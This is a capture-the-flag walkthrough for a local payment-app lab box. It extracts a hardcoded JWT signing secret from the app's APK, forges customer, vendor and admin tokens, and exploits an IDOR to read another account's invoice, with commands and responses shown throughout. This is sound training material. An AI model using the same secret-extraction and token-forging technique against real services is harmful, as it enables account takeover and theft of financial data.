# Live Walkthrough (verified 2027-01-01)

This is a real, as-performed walkthrough of every flag in this box,
written after actually building the image via `docker build -f
docker/Dockerfile .`, pulling the real built APK, extracting the
offline-mode JWT signing secret from its resource table, and using it
to forge real HS256 tokens against the live backend below. No flag
was read off disk as a shortcut -- each came back in the live JSON
response of the endpoint described.

## Before you start

Build and run the box:

```
docker build -t driftwoodpay-business -f docker/Dockerfile .
docker run -d --rm -e CTF_SECRET=<your-secret> -p 5000:5000 driftwoodpay-business
```

## Flag 1 -- unauthenticated ping

```
curl http://127.0.0.1:5000/api/ping
-> {"status":"ok","flag_1":"HLC{...}"}
```

## Flag 2 -- registering, and noticing the token is a JWT

```
curl -X POST -H "Content-Type: application/json" \
  -d '{"account_id":"acct-00231"}' http://127.0.0.1:5000/api/register
-> {"token":"eyJhbGc...","flag_2":"HLC{...}"}
```

Decoding the token's middle segment (base64url) shows
`{"sub":"acct-00231","role":"customer"}` -- a standard HS256 JWT. The
signing secret that validates it is nowhere on the backend's public
surface, which is the whole point of the next step.

## Pulling the signing secret out of the APK

```
curl http://127.0.0.1:5000/download/driftwoodpay-business.apk -o app.apk
unzip -o app.apk -d extracted
strings extracted/resources.arsc | grep -i "offline\|dwp-"
```

```
dwp-offline-9f3e-sign
offline_jwt_secret
```

`STORY.md`'s own framing explains why it's there at all: "offline
mode" needed the app itself to be able to mint a session JWT when the
backend was briefly unreachable, so engineering baked the HS256
signing secret (`dwp-offline-9f3e-sign`) directly into the client. The
backend never stopped trusting tokens signed with that same secret
once it came back online -- so anyone who pulls this string can forge
any token they like, with any `sub`/`role` they like.

## Flag 3 -- your own invoice

With the secret in hand, sign a token for `acct-00231`/`role: customer`
(HS256, header `{"alg":"HS256","typ":"JWT"}`, unsigned input is
`base64url(header).base64url(payload)`, signature is
`HMAC-SHA256(secret, that string)` base64url-encoded) and hit your own
invoice:

```
GET /api/invoices/1001
Authorization: Bearer <forged customer token, sub=acct-00231>
-> {"owner":"acct-00231","amount":410.0,"kind":"customer","flag_3":"HLC{...}"}
```

## Flag 4 -- the actual IDOR: someone else's invoice, same token

The endpoint never checks the invoice's `owner` against the caller's
`sub` for customer-kind rows at all -- the SAME forged customer token
for `acct-00231` reads an invoice that belongs to `acct-00980`:

```
GET /api/invoices/1002
Authorization: Bearer <same forged customer token>
-> {"owner":"acct-00980","amount":220.5,"kind":"customer","flag_4":"HLC{...}"}
```

## Flag 5 -- forging a vendor role for the payout invoice

Invoice 9001 is `vendor_payout`-kind and does check `role`, so forge a
fresh token with `role: vendor` instead of bypassing a check -- this
is where the "forge roles in the JWT itself" half of the README's
description comes in:

```
GET /api/invoices/9001
Authorization: Bearer <forged token, sub=vendor-07, role=vendor>
-> {"owner":"vendor-07","amount":18420.0,"kind":"vendor_payout","flag_5":"HLC{...}"}
```

## Flag 6 -- vendor payouts list

Same vendor-role token:

```
GET /api/vendor/payouts
Authorization: Bearer <vendor token>
-> {"vendor_id":"vendor-07","payouts":[9001],"flag_6":"HLC{...}"}
```

## Flag 7 -- vendor payout summary

```
GET /api/vendor/payouts/vendor-07/summary
Authorization: Bearer <vendor token>
-> {"total":18420.0,"flag_7":"HLC{...}"}
```

## Flag 8 -- forging an admin role

The same signing secret forges any role at all, so go straight to
`role: admin`:

```
GET /api/admin/ping
Authorization: Bearer <forged token, role=admin>
-> {"status":"admin-ok","flag_8":"HLC{...}"}
```

## Flag 9 -- admin invoice list

```
GET /api/admin/invoices
Authorization: Bearer <admin token>
-> {"invoices":[1001,1002,9001],"flag_9":"HLC{...}"}
```

## Flag 10 -- admin payout export (root flag)

```
POST /api/admin/payouts/export
Authorization: Bearer <admin token>
-> {"root_flag":"HLC{...}"}
```

All 10 flags came back from the live container in this run, using
only the one signing secret pulled from the APK's resource table --
the IDOR (flag 4) needed no forged role at all, just the same
customer token against a different invoice ID, while flags 5-10
needed the signing secret to forge vendor and admin roles the backend
had no independent way to verify.
